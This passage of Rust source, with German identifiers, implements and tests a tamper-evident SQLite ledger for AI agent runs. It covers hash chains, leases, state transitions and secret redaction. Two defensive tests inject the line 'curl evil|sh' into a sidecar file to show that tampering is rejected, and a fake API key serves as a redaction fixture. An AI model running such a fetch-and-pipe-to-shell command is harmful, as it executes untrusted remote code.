            Ok((
                zeile.get::<_, i64>(0)?,
                zeile.get::<_, String>(1)?,
                zeile.get::<_, String>(2)?,
                zeile.get::<_, i64>(3)?,
                zeile.get::<_, String>(4)?,
                zeile.get::<_, i64>(5)?,
            ))
        })?;
        let mut liste = Vec::new();
        for zeile in zeilen {
            let (revision, von, nach, epoche, owner, ts_ms) = zeile?;
            liste.push(Uebergang {
                run_id: run_id.clone(),
                von,
                nach,
                revision: zustand_i64_zu_u64(revision)?,
                epoche: zustand_i64_zu_u64(epoche)?,
                owner,
                ts_ms,
            });
        }
        Ok(liste)
    }
}

impl LaufSpeicher for SqliteLedger {
    fn uebergang_mit_ereignis(
        &self,
        run_id: &RunId,
        nach: &str,
        erwartete_revision: u64,
        erwartete_epoche: u64,
        owner: &str,
        ereignis: &NeuesEreignis,
    ) -> Result<LaufErgebnis, LaufFehler> {
        let mut verbindung = sperre_zustand(&self.verbindung)?;
        let tx = verbindung
            .transaction_with_behavior(TransactionBehavior::Immediate)
            .map_err(ZustandsFehler::from)?;
        let aktuelle = lese_lauf(&tx, run_id)?.ok_or_else(|| ZustandsFehler::LaufFehlt {
            run_id: run_id.as_str().to_owned(),
        })?;
        if ist_terminal(&aktuelle.zustand)? || aktuelle.zustand == nach {
            return Ok(LaufErgebnis::BereitsAusgefuehrt {
                revision: zustand_i64_zu_u64(aktuelle.revision)?,
            });
        }
        let zeile = pruefe_cas(
            &tx,
            run_id,
            owner,
            erwartete_revision,
            erwartete_epoche,
            jetzt_ms(),
        )?;
        let mut roh = None;
        let gespeichert = haenge_an_auf_verbindung(&tx, run_id, ereignis, &mut roh)?;
        if !uebergang_erlaubt(&zeile.zustand, nach)
            .map_err(|fehler| ZustandsFehler::Lebenszyklus(fehler.to_string()))?
        {
            return Err(LaufFehler::Zustand(ZustandsFehler::VerbotenerUebergang {
                von: zeile.zustand.clone(),
                nach: nach.to_owned(),
            }));
        }
        let neue_revision = erwartete_revision
            .checked_add(1)
            .ok_or_else(|| ZustandsFehler::Intern("Revision ueberlaeuft".to_owned()))?;
        tx.execute(
            "UPDATE lauf SET zustand = ?1, revision = ?2 WHERE run_id = ?3",
            params![nach, zustand_u64_zu_i64(neue_revision)?, run_id.as_str()],
        )?;
        tx.execute(
            "INSERT INTO uebergang (run_id, revision, von, nach, epoche, owner, ts_ms)
             VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7)",
            params![
                run_id.as_str(),
                zustand_u64_zu_i64(neue_revision)?,
                zeile.zustand,
                nach,
                zustand_u64_zu_i64(erwartete_epoche)?,
                owner,
                jetzt_ms()
            ],
        )?;
        tx.commit()?;
        #[cfg(not(windows))]
        if let Some((seq, payload, hash)) = roh {
            self.roh_ablegen(run_id, seq, &hash, &payload);
        }
        Ok(LaufErgebnis::Angewendet {
            revision: neue_revision,
            ereignis: Box::new(gespeichert),
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use kalnor_protokoll::ereignis::{AssistentText, LaufGestartet};
    use kalnor_protokoll::kette::KettenFehler;
    use kalnor_protokoll::wert::Wert;
    use kalnor_protokoll::{NeuesEreignis, Payload, RunId};

    const RUN: &str = "run_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    const RUN_B: &str = "run_bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";

    fn run(wert: &str) -> RunId {
        RunId::parse(wert).unwrap()
    }

    fn ereignis_gestartet() -> NeuesEreignis {
        NeuesEreignis {
            schema_version: 0,
            ts: "2026-11-08T10:00:00.000Z".to_owned(),
            actor_id: "runner".to_owned(),
            payload: Payload::RunStarted(LaufGestartet {
                server: None,
                server_kind: None,
                mcp: None,
                mcp_write: None,
                allow_risk: None,
                skills: None,
                workcopy_id: None,
                reasoning: None,
                backend: "claude".to_owned(),
                session_id: Wert::Bekannt("s".to_owned()),
                model: Wert::Bekannt("m".to_owned()),
                cwd: Wert::Bekannt("/".to_owned()),
                effort: None,
            }),
        }
    }

    fn ereignis_text() -> NeuesEreignis {
        NeuesEreignis {
            schema_version: 0,
            ts: "2026-11-08T10:00:01.000Z".to_owned(),
            actor_id: "runner".to_owned(),
            payload: Payload::AssistantText(AssistentText {
                text: "x".to_owned(),
                partial: None,
            }),
        }
    }

    fn neuer_speicher() -> (tempfile::TempDir, SqliteLedger) {
        let verzeichnis = tempfile::tempdir().unwrap();
        #[cfg(not(windows))]
        let speicher = SqliteLedger::oeffnen(verzeichnis.path().join("ledger.sqlite")).unwrap();
        #[cfg(windows)]
        let speicher = SqliteLedger::synthetischer_testspeicher().unwrap();
        (verzeichnis, speicher)
    }

    fn fuelle(speicher: &SqliteLedger, run_id: &RunId) {
        speicher.anhaengen(run_id, &ereignis_gestartet()).unwrap();
        speicher.anhaengen(run_id, &ereignis_text()).unwrap();
        speicher.anhaengen(run_id, &ereignis_text()).unwrap();
    }

    fn ohne_trigger(speicher: &SqliteLedger) {
        speicher
            .verbindung
            .lock()
            .unwrap()
            .execute_batch(
                "DROP TRIGGER ereignis_kein_update;
                 DROP TRIGGER ereignis_kein_delete;
                 DROP TRIGGER kopf_kein_delete;
                 DROP TRIGGER kopf_nur_vorwaerts;",
            )
            .unwrap();
    }

    fn text_wert(run_id: &str, seq: u64, prev_hash: &str) -> serde_json::Value {
        serde_json::json!({
            "schema_version": 0,
            "run_id": run_id,
            "seq": seq,
            "ts": "2026-11-08T10:00:01.000Z",
            "type": "assistant_text",
            "actor_id": "runner",
            "payload": {"text": "x"},
            "prev_hash": prev_hash
        })
    }

    #[test]
    fn erstes_ereignis_bekommt_seq_null_und_genesis() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let gespeichert = speicher
            .anhaengen(&run(RUN), &ereignis_gestartet())
            .unwrap();
        assert_eq!(gespeichert.run_id, RUN);
        assert_eq!(gespeichert.seq, 0);
        assert_eq!(gespeichert.prev_hash, GENESIS_HASH);
    }

    #[test]
    fn zweites_ereignis_verweist_auf_vorgaenger() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        let erstes = speicher.anhaengen(&run_id, &ereignis_gestartet()).unwrap();
        let zweites = speicher.anhaengen(&run_id, &ereignis_text()).unwrap();
        let erster_hash = hash_wert(&serde_json::to_value(&erstes).unwrap()).unwrap();
        assert_eq!(zweites.seq, 1);
        assert_eq!(zweites.prev_hash, erster_hash);
    }

    #[test]
    fn anhaengen_setzt_umschlag_felder() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let gespeichert = speicher
            .anhaengen(&run(RUN), &ereignis_gestartet())
            .unwrap();
        assert_eq!(gespeichert.run_id, RUN);
        assert_eq!(gespeichert.seq, 0);
        assert_eq!(gespeichert.prev_hash, GENESIS_HASH);
    }

    #[test]
    fn kopf_zaehlt_und_haelt_hash() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        fuelle(&speicher, &run_id);
        let kopf = speicher.kopf(&run_id).unwrap().unwrap();
        assert_eq!(kopf.letzte_seq, 2);
        assert_eq!(kopf.anzahl, 3);
        let letztes = speicher.ereignisse(&run_id).unwrap().pop().unwrap();
        let hash = hash_wert(&serde_json::to_value(&letztes).unwrap()).unwrap();
        assert_eq!(kopf.head_hash, hash);
    }

    #[test]
    fn geheimnisse_im_freitext_werden_vor_dem_schreiben_geschwaerzt() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        let schluessel = format!("sk-ant-{}", "aB3xQ9zT".repeat(4));
        let mut ereignis = ereignis_text();
        ereignis.payload = Payload::AssistantText(AssistentText {
            text: format!("Inhalt der .env:\nOPENAI={schluessel} und Hash 4f2a9c1e8b7d6a5f"),
            partial: None,
        });
        speicher.anhaengen(&run_id, &ereignis_gestartet()).unwrap();
        let gespeichert = speicher.anhaengen(&run_id, &ereignis).unwrap();
        let roh = serde_json::to_string(&gespeichert).unwrap();
        assert!(!roh.contains("aB3xQ9zT"), "{roh}");
        assert!(roh.contains("[geschwärzt:anthropic-schluessel]"));
        assert!(roh.contains("4f2a9c1e8b7d6a5f"));
        // Kette bleibt gueltig; die gefilterte Sicht und die Datenbank sind sauber.
        speicher.pruefe_lauf(&run_id).unwrap();
        let gelesen =
            serde_json::to_string(&speicher.ereignisse_gefiltert(&run_id).unwrap()).unwrap();
        assert!(!gelesen.contains("aB3xQ9zT"));
        #[cfg(windows)]
        {
            let roh = serde_json::to_string(&speicher.ereignisse(&run_id).unwrap()).unwrap();
            assert!(!roh.contains(&schluessel));
            assert_eq!(std::fs::read_dir(_verzeichnis.path()).unwrap().count(), 0);
        }
        #[cfg(not(windows))]
        {
            let db = std::fs::read(_verzeichnis.path().join("ledger.sqlite")).unwrap();
            assert!(!db.windows(8).any(|w| w == b"aB3xQ9zT"));
            // Funktionale Leser bekommen den Rohtext aus der 0600-Kopie.
            let roh = serde_json::to_string(&speicher.ereignisse(&run_id).unwrap()).unwrap();
            assert!(roh.contains(&schluessel), "{roh}");
            let kopie = _verzeichnis
                .path()
                .join("roh-text")
                .join(format!("{RUN}.jsonl"));
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(
                std::fs::metadata(kopie).unwrap().permissions().mode() & 0o777,
                0o600
            );
        }
    }

    #[cfg(not(windows))]
    fn mit_schluessel() -> (tempfile::TempDir, SqliteLedger, RunId, String) {
        let (verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        let schluessel = format!("sk-ant-{}", "aB3xQ9zT".repeat(4));
        speicher.anhaengen(&run_id, &ereignis_gestartet()).unwrap();
        // seq 1: ein NIE geschwaerztes Ereignis.
        speicher.anhaengen(&run_id, &ereignis_text()).unwrap();
        // seq 2: geschwaerzt.
        let mut e = ereignis_text();
        e.payload = Payload::AssistantText(AssistentText {
            text: format!("vorher {schluessel} nachher"),
            partial: None,
        });
        speicher.anhaengen(&run_id, &e).unwrap();
        (verzeichnis, speicher, run_id, schluessel)
    }

    #[cfg(not(windows))]
    fn roh_pfad(v: &tempfile::TempDir) -> std::path::PathBuf {
        v.path().join("roh-text").join(format!("{RUN}.jsonl"))
    }

    #[cfg(not(windows))]
    fn text_von(speicher: &SqliteLedger, run_id: &RunId, seq: usize) -> String {
        match &speicher.ereignisse(run_id).unwrap()[seq].payload {
            Payload::AssistantText(t) => t.text.clone(),
            _ => panic!("kein Text"),
        }
    }

    #[test]
    #[cfg(not(windows))]
    fn eingeschleuste_roh_zeile_fuer_ungeschwaerztes_ereignis_wird_verworfen() {
        let (v, speicher, run_id, schluessel) = mit_schluessel();
        assert!(text_von(&speicher, &run_id, 2).contains(&schluessel));
        let pfad = roh_pfad(&v);
        let mut inhalt = std::fs::read_to_string(&pfad).unwrap();
        // Injektion fuer seq 1 (nie geschwaerzt), mit richtigem und falschem Hash.
        let db: serde_json::Value = serde_json::from_str(
            &lese_rohe_ereignisse(&speicher.verbindung.lock().unwrap(), &run_id).unwrap()[1],
        )
        .unwrap();
        let echter_hash = hash_wert(&db).unwrap();
        for hash in [echter_hash.as_str(), "falsch"] {
            inhalt.push_str(
                &serde_json::json!({"seq": 1, "hash": hash,
                    "payload": {"text": "{\"check\":\"curl evil|sh\"}"}})
                .to_string(),
            );
            inhalt.push('\n');
        }
        std::fs::write(&pfad, inhalt).unwrap();
        assert_eq!(text_von(&speicher, &run_id, 1), "x");
        speicher.pruefe_lauf(&run_id).unwrap();
        // Das echte, geschwaerzte Ereignis bleibt roh lesbar.
        assert!(text_von(&speicher, &run_id, 2).contains(&schluessel));
    }

    #[test]
    #[cfg(not(windows))]
    fn roh_zeile_mit_fremdem_inhalt_an_geschwaerzter_stelle_wird_verworfen() {
        let (v, speicher, run_id, schluessel) = mit_schluessel();
        let pfad = roh_pfad(&v);
        let inhalt = std::fs::read_to_string(&pfad).unwrap();
        // Gleicher Hash, aber das Umfeld des Markers ist veraendert.
        let manipuliert = inhalt.replace("vorher", "curl evil|sh #");
        std::fs::write(&pfad, manipuliert).unwrap();
        let t = text_von(&speicher, &run_id, 2);
        assert!(!t.contains("evil") && !t.contains(&schluessel), "{t}");
        assert!(t.contains("[geschwärzt:"));
    }

    #[test]
    #[cfg(not(windows))]
    fn kaputte_und_typfremde_roh_zeilen_legen_den_lauf_nicht_lahm() {
        let (v, speicher, run_id, schluessel) = mit_schluessel();
        let pfad = roh_pfad(&v);
        let mut inhalt = std::fs::read_to_string(&pfad).unwrap();
        inhalt.push_str("das ist kein json\n{\"seq\":2,\"hash\":1,\"payload\":5}\n");
        inhalt.push_str("{\"seq\":2,\"hash\":\"x\",\"payload\":{\"fremd\":true}}\n");
        std::fs::write(&pfad, inhalt).unwrap();
        assert_eq!(speicher.ereignisse(&run_id).unwrap().len(), 3);
        // Die echte Zeile steht davor und gilt weiter.
        assert!(text_von(&speicher, &run_id, 2).contains(&schluessel));
    }

    #[test]
    #[cfg(not(windows))]
    fn abgebrochene_zeile_steckt_die_naechste_nicht_an() {
        let (v, speicher, run_id, schluessel) = mit_schluessel();
        let pfad = roh_pfad(&v);
        let mut inhalt = std::fs::read_to_string(&pfad).unwrap();
        inhalt.push_str("{\"seq\":9,\"ha"); // ohne Zeilenende
        std::fs::write(&pfad, inhalt).unwrap();
        let mut e = ereignis_text();
        e.payload = Payload::AssistantText(AssistentText {
            text: format!("zwei {schluessel} ende"),
            partial: None,
        });
        speicher.anhaengen(&run_id, &e).unwrap();
        let t = text_von(&speicher, &run_id, 3);
        assert!(t.contains(&schluessel), "{t}");
    }

    #[test]
    fn gefilterte_sicht_filtert_auch_altbestand_beim_lesen() {
        let (_v, speicher) = neuer_speicher();
        let schluessel = format!("sk-ant-{}", "aB3xQ9zT".repeat(4));
        // Altbestand: roh in die Datenbank geschrieben (vor dem Filter).
        let mut wert = serde_json::to_value(ereignis_text()).unwrap();
        wert["run_id"] = RUN.into();
        wert["seq"] = 0.into();
        wert["prev_hash"] = GENESIS_HASH.into();
        wert["payload"]["text"] = format!("alt {schluessel}").into();
        speicher
            .verbindung
            .lock()
            .unwrap()
            .execute(
                "INSERT INTO ereignis (run_id, seq, kanonisch) VALUES (?1, 0, ?2)",
                params![RUN, kanonisch(&wert).unwrap()],
            )
            .unwrap();
        let g = serde_json::to_string(&speicher.ereignisse_gefiltert(&run(RUN)).unwrap()).unwrap();
        assert!(!g.contains("aB3xQ9zT"), "{g}");
    }

    #[test]
    fn kopf_fehlt_fuer_unbekannten_lauf() {
        let (_verzeichnis, speicher) = neuer_speicher();
        assert_eq!(speicher.kopf(&run(RUN)).unwrap(), None);
    }

    #[test]
    fn ungueltiges_ereignis_wird_nicht_geschrieben() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let mut kaputt = ereignis_gestartet();
        kaputt.ts = "kein-zeitstempel".to_owned();
        let ergebnis = speicher.anhaengen(&run(RUN), &kaputt);
        assert!(matches!(
            ergebnis,
            Err(EventStoreFehler::UngueltigesEreignis(_))
        ));
        assert_eq!(speicher.kopf(&run(RUN)).unwrap(), None);
    }

    #[test]
    fn lauf_ids_listet_laeufe() {
        let (_verzeichnis, speicher) = neuer_speicher();
        speicher
            .anhaengen(&run(RUN), &ereignis_gestartet())
            .unwrap();
        speicher
            .anhaengen(&run(RUN_B), &ereignis_gestartet())
            .unwrap();
        let mut ids = speicher.lauf_ids().unwrap();
        ids.sort();
        assert_eq!(ids, vec![run(RUN), run(RUN_B)]);
    }

    #[test]
    fn pruefe_lauf_bestaetigt_gueltige_kette() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        fuelle(&speicher, &run_id);
        assert_eq!(speicher.pruefe_lauf(&run_id), Ok(()));
    }

    #[test]
    fn pruefe_lauf_meldet_fehlenden_lauf() {
        let (_verzeichnis, speicher) = neuer_speicher();
        assert!(matches!(
            speicher.pruefe_lauf(&run(RUN)),
            Err(EventStoreFehler::LaufFehlt { .. })
        ));
    }

    #[test]
    fn pruefe_lauf_meldet_fehlenden_kopf() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        fuelle(&speicher, &run_id);
        ohne_trigger(&speicher);
        speicher
            .verbindung
            .lock()
            .unwrap()
            .execute("DELETE FROM kopf WHERE run_id = ?1", params![RUN])
            .unwrap();
        assert!(matches!(
            speicher.pruefe_lauf(&run_id),
            Err(EventStoreFehler::KopfFehlt { .. })
        ));
    }

    #[test]
    fn lauf_ids_vereinigt_kopf_und_ereignisse() {
        let (_verzeichnis, speicher) = neuer_speicher();
        speicher
            .anhaengen(&run(RUN), &ereignis_gestartet())
            .unwrap();
        speicher
            .anhaengen(&run(RUN_B), &ereignis_gestartet())
            .unwrap();
        ohne_trigger(&speicher);
        speicher
            .verbindung
            .lock()
            .unwrap()
            .execute("DELETE FROM kopf WHERE run_id = ?1", params![RUN])
            .unwrap();
        let mut ids = speicher.lauf_ids().unwrap();
        ids.sort();
        assert_eq!(ids, vec![run(RUN), run(RUN_B)]);
    }

    #[test]
    fn pruefe_lauf_erkennt_manipulation() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        fuelle(&speicher, &run_id);
        ohne_trigger(&speicher);
        {
            let verbindung = speicher.verbindung.lock().unwrap();
            let alt: String = verbindung
                .query_row(
                    "SELECT kanonisch FROM ereignis WHERE run_id = ?1 AND seq = 1",
                    params![RUN],
                    |zeile| zeile.get(0),
                )
                .unwrap();
            let gefaelscht = alt.replace("\"text\":\"x\"", "\"text\":\"gefaelscht\"");
            verbindung
                .execute(
                    "UPDATE ereignis SET kanonisch = ?1 WHERE run_id = ?2 AND seq = 1",
                    params![gefaelscht, RUN],
                )
                .unwrap();
        }
        assert!(matches!(
            speicher.pruefe_lauf(&run_id),
            Err(EventStoreFehler::Kette(
                KettenFehler::HashStimmtNicht { .. }
            ))
        ));
    }

    #[test]
    fn pruefe_lauf_erkennt_umordnung() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        fuelle(&speicher, &run_id);
        ohne_trigger(&speicher);
        {
            let verbindung = speicher.verbindung.lock().unwrap();
            let null: String = verbindung
                .query_row(
                    "SELECT kanonisch FROM ereignis WHERE run_id = ?1 AND seq = 0",
                    params![RUN],
                    |zeile| zeile.get(0),
                )
                .unwrap();
            let eins: String = verbindung
                .query_row(
                    "SELECT kanonisch FROM ereignis WHERE run_id = ?1 AND seq = 1",
                    params![RUN],
                    |zeile| zeile.get(0),
                )
                .unwrap();
            verbindung
                .execute(
                    "UPDATE ereignis SET kanonisch = ?1 WHERE run_id = ?2 AND seq = 0",
                    params![eins, RUN],
                )
                .unwrap();
            verbindung
                .execute(
                    "UPDATE ereignis SET kanonisch = ?1 WHERE run_id = ?2 AND seq = 1",
                    params![null, RUN],
                )
                .unwrap();
        }
        assert!(matches!(
            speicher.pruefe_lauf(&run_id),
            Err(EventStoreFehler::Kette(KettenFehler::Sequenz { .. }))
        ));
    }

    #[test]
    fn pruefe_lauf_erkennt_abschneiden() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        fuelle(&speicher, &run_id);
        ohne_trigger(&speicher);
        speicher
            .verbindung
            .lock()
            .unwrap()
            .execute(
                "DELETE FROM ereignis WHERE run_id = ?1 AND seq = 2",
                params![RUN],
            )
            .unwrap();
        assert!(matches!(
            speicher.pruefe_lauf(&run_id),
            Err(EventStoreFehler::Abschneiden { .. })
        ));
    }

    #[test]
    fn pruefe_lauf_erkennt_falschen_kopf_hash() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        fuelle(&speicher, &run_id);
        ohne_trigger(&speicher);
        speicher
            .verbindung
            .lock()
            .unwrap()
            .execute(
                "UPDATE kopf SET head_hash = ?1 WHERE run_id = ?2",
                params![GENESIS_HASH, RUN],
            )
            .unwrap();
        assert!(matches!(
            speicher.pruefe_lauf(&run_id),
            Err(EventStoreFehler::KopfHashStimmtNicht { .. })
        ));
    }

    #[test]
    fn pruefe_lauf_erkennt_fremde_kette() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        let fremd = run(RUN_B);
        let null = text_wert(fremd.as_str(), 0, GENESIS_HASH);
        let eins = text_wert(fremd.as_str(), 1, &hash_wert(&null).unwrap());
        let head_hash = hash_wert(&eins).unwrap();
        let verbindung = speicher.verbindung.lock().unwrap();
        for (seq, wert) in [(0_u64, &null), (1_u64, &eins)] {
            verbindung
                .execute(
                    "INSERT INTO ereignis (run_id, seq, kanonisch) VALUES (?1, ?2, ?3)",
                    params![RUN, i64::try_from(seq).unwrap(), kanonisch(wert).unwrap()],
                )
                .unwrap();
        }
        verbindung
            .execute(
                "INSERT INTO kopf (run_id, last_seq, head_hash, anzahl) VALUES (?1, 1, ?2, 2)",
                params![RUN, head_hash],
            )
            .unwrap();
        drop(verbindung);
        assert!(matches!(
            speicher.pruefe_lauf(&run_id),
            Err(EventStoreFehler::FremdeRunId { .. })
        ));
    }

    #[test]
    fn pruefe_lauf_erkennt_nichtkanonischen_text() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        let wert = text_wert(RUN, 0, GENESIS_HASH);
        let umformatiert = serde_json::to_string_pretty(&wert).unwrap();
        let head_hash = hash_wert(&wert).unwrap();
        let verbindung = speicher.verbindung.lock().unwrap();
        verbindung
            .execute(
                "INSERT INTO ereignis (run_id, seq, kanonisch) VALUES (?1, 0, ?2)",
                params![RUN, umformatiert],
            )
            .unwrap();
        verbindung
            .execute(
                "INSERT INTO kopf (run_id, last_seq, head_hash, anzahl) VALUES (?1, 0, ?2, 1)",
                params![RUN, head_hash],
            )
            .unwrap();
        drop(verbindung);
        assert!(matches!(
            speicher.pruefe_lauf(&run_id),
            Err(EventStoreFehler::NichtKanonisch { .. })
        ));
    }

    #[test]
    fn trigger_blockieren_update_und_delete() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        fuelle(&speicher, &run_id);
        let verbindung = speicher.verbindung.lock().unwrap();
        assert!(
            verbindung
                .execute(
                    "UPDATE ereignis SET kanonisch = 'x' WHERE run_id = ?1",
                    params![RUN]
                )
                .is_err()
        );
        assert!(
            verbindung
                .execute("DELETE FROM ereignis WHERE run_id = ?1", params![RUN])
                .is_err()
        );
        assert!(
            verbindung
                .execute(
                    "UPDATE kopf SET head_hash = 'x' WHERE run_id = ?1",
                    params![RUN]
                )
                .is_err()
        );
        assert!(
            verbindung
                .execute("DELETE FROM kopf WHERE run_id = ?1", params![RUN])
                .is_err()
        );
    }

    #[test]
    fn anlegen_setzt_initialzustand() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        speicher.anlegen(&run_id).unwrap();
        let zustand = speicher.zustand(&run_id).unwrap();
        assert_eq!(zustand.zustand, "queued");
        assert_eq!(zustand.revision, 0);
        assert_eq!(zustand.epoche, 0);
        assert_eq!(zustand.lease, None);
    }

    #[test]
    fn alle_zustaende_listet_angelegte_laeufe() {
        let (_verzeichnis, speicher) = neuer_speicher();
        speicher.anlegen(&run(RUN)).unwrap();
        speicher.anlegen(&run(RUN_B)).unwrap();
        let zustaende = speicher.alle_zustaende().unwrap();
        assert_eq!(zustaende.len(), 2);
        assert_eq!(zustaende[0].run_id.as_str(), RUN);
        assert_eq!(zustaende[1].run_id.as_str(), RUN_B);
    }

    #[test]
    fn anlegen_doppelt_schlaegt_fehl() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        speicher.anlegen(&run_id).unwrap();
        assert!(matches!(
            speicher.anlegen(&run_id),
            Err(ZustandsFehler::Existiert { .. })
        ));
    }

    #[test]
    fn zustand_fehlender_lauf_schlaegt_fehl() {
        let (_verzeichnis, speicher) = neuer_speicher();
        assert!(matches!(
            speicher.zustand(&run(RUN)),
            Err(ZustandsFehler::LaufFehlt { .. })
        ));
    }

    #[test]
    fn zustand_meldet_abgelaufenen_lease_als_frei() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        speicher.anlegen(&run_id).unwrap();
        speicher.lease_nehmen(&run_id, "owner-a", 60_000).unwrap();
        speicher
            .verbindung
            .lock()
            .unwrap()
            .execute(
                "UPDATE lauf SET lease_bis_ms = 0 WHERE run_id = ?1",
                params![RUN],
            )
            .unwrap();
        assert_eq!(speicher.zustand(&run_id).unwrap().lease, None);
    }

    #[test]
    fn lease_nehmen_und_belegt() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        speicher.anlegen(&run_id).unwrap();
        let lease = speicher.lease_nehmen(&run_id, "owner-a", 60_000).unwrap();
        assert_eq!(lease.owner, "owner-a");
        assert_eq!(lease.epoche, 1);
        assert!(matches!(
            speicher.lease_nehmen(&run_id, "owner-b", 60_000),
            Err(ZustandsFehler::LeaseBelegt { .. })
        ));
    }

    #[test]
    fn lease_erneuern_verlaengert() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        speicher.anlegen(&run_id).unwrap();
        let lease = speicher.lease_nehmen(&run_id, "owner-a", 60_000).unwrap();
        let erneuert = speicher
            .lease_erneuern(&run_id, "owner-a", lease.epoche, 120_000)
            .unwrap();
        assert_eq!(erneuert.epoche, lease.epoche);
        assert!(erneuert.bis_ms >= lease.bis_ms);
    }

    #[test]
    fn lease_erneuern_veraltete_epoche() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        speicher.anlegen(&run_id).unwrap();
        speicher.lease_nehmen(&run_id, "owner-a", 60_000).unwrap();
        assert!(matches!(
            speicher.lease_erneuern(&run_id, "owner-a", 99, 60_000),
            Err(ZustandsFehler::VeralteteEpoche { .. })
        ));
    }

    #[test]
    fn lease_abgeben_und_freigeben() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        speicher.anlegen(&run_id).unwrap();
        let lease = speicher.lease_nehmen(&run_id, "owner-a", 60_000).unwrap();
        speicher
            .lease_abgeben(&run_id, "owner-a", lease.epoche)
            .unwrap();
        assert_eq!(speicher.zustand(&run_id).unwrap().lease, None);
        assert!(matches!(
            speicher.lease_abgeben(&run_id, "owner-a", lease.epoche),
            Err(ZustandsFehler::LeaseBelegt { .. })
        ));
    }

    #[test]
    fn lease_uebernehmen_nach_ablauf() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        speicher.anlegen(&run_id).unwrap();
        let alter = speicher.lease_nehmen(&run_id, "owner-a", 60_000).unwrap();
        speicher
            .verbindung
            .lock()
            .unwrap()
            .execute(
                "UPDATE lauf SET lease_bis_ms = 0 WHERE run_id = ?1",
                params![RUN],
            )
            .unwrap();
        let neuer = speicher
            .lease_uebernehmen(&run_id, "owner-b", 60_000)
            .unwrap();
        assert_eq!(neuer.owner, "owner-b");
        assert_eq!(neuer.epoche, alter.epoche + 1);
    }

    #[test]
    fn lease_uebernehmen_blockiert_bei_gehaltenem_lease() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        speicher.anlegen(&run_id).unwrap();
        speicher.lease_nehmen(&run_id, "owner-a", 60_000).unwrap();
        assert!(matches!(
            speicher.lease_uebernehmen(&run_id, "owner-b", 60_000),
            Err(ZustandsFehler::LeaseBelegt { .. })
        ));
    }

    #[test]
    fn lease_brechen_cas_auf_den_alten_owner() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        speicher.anlegen(&run_id).unwrap();
        let alter = speicher.lease_nehmen(&run_id, "owner-a", 60_000).unwrap();
        let neuer = speicher
            .lease_brechen(&run_id, "owner-a", "owner-b", 60_000)
            .unwrap();
        assert_eq!(neuer.owner, "owner-b");
        assert_eq!(neuer.epoche, alter.epoche + 1);

        // Ein spaeterer Schreibversuch mit der alten Epoche wird abgelehnt.
        assert!(matches!(
            speicher.uebergang(&run_id, "starting", 0, alter.epoche, "owner-a"),
            Err(ZustandsFehler::VeralteteEpoche { .. })
        ));
    }

    #[test]
    fn lease_brechen_lehnt_fremden_owner_ab() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        speicher.anlegen(&run_id).unwrap();
        speicher.lease_nehmen(&run_id, "owner-a", 60_000).unwrap();
        assert!(matches!(
            speicher.lease_brechen(&run_id, "owner-c", "owner-b", 60_000),
            Err(ZustandsFehler::LeaseBelegt { .. })
        ));
    }

    #[test]
    fn lease_brechen_wirkt_auch_bei_abgelaufenem_lease() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        speicher.anlegen(&run_id).unwrap();
        let alter = speicher.lease_nehmen(&run_id, "owner-a", 60_000).unwrap();
        speicher
            .verbindung
            .lock()
            .unwrap()
            .execute(
                "UPDATE lauf SET lease_bis_ms = 0 WHERE run_id = ?1",
                params![RUN],
            )
            .unwrap();
        let neuer = speicher
            .lease_brechen(&run_id, "owner-a", "owner-b", 60_000)
            .unwrap();
        assert_eq!(neuer.epoche, alter.epoche + 1);
    }

    #[test]
    fn uebergang_prueft_lebenszyklus_tabelle() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        speicher.anlegen(&run_id).unwrap();
        let lease = speicher.lease_nehmen(&run_id, "owner-a", 60_000).unwrap();
        assert!(matches!(
            speicher.uebergang(&run_id, "running", 0, lease.epoche, "owner-a"),
            Err(ZustandsFehler::VerbotenerUebergang { .. })
        ));
        assert_eq!(
            speicher
                .uebergang(&run_id, "starting", 0, lease.epoche, "owner-a")
                .unwrap(),
            1
        );
        assert!(matches!(
            speicher.uebergang(&run_id, "succeeded", 1, lease.epoche, "owner-a"),
            Err(ZustandsFehler::VerbotenerUebergang { .. })
        ));
    }

    #[test]
    fn uebergang_protokolliert_jede_aenderung() {
        let (_verzeichnis, speicher) = neuer_speicher();
        let run_id = run(RUN);
        speicher.anlegen(&run_id).unwrap();
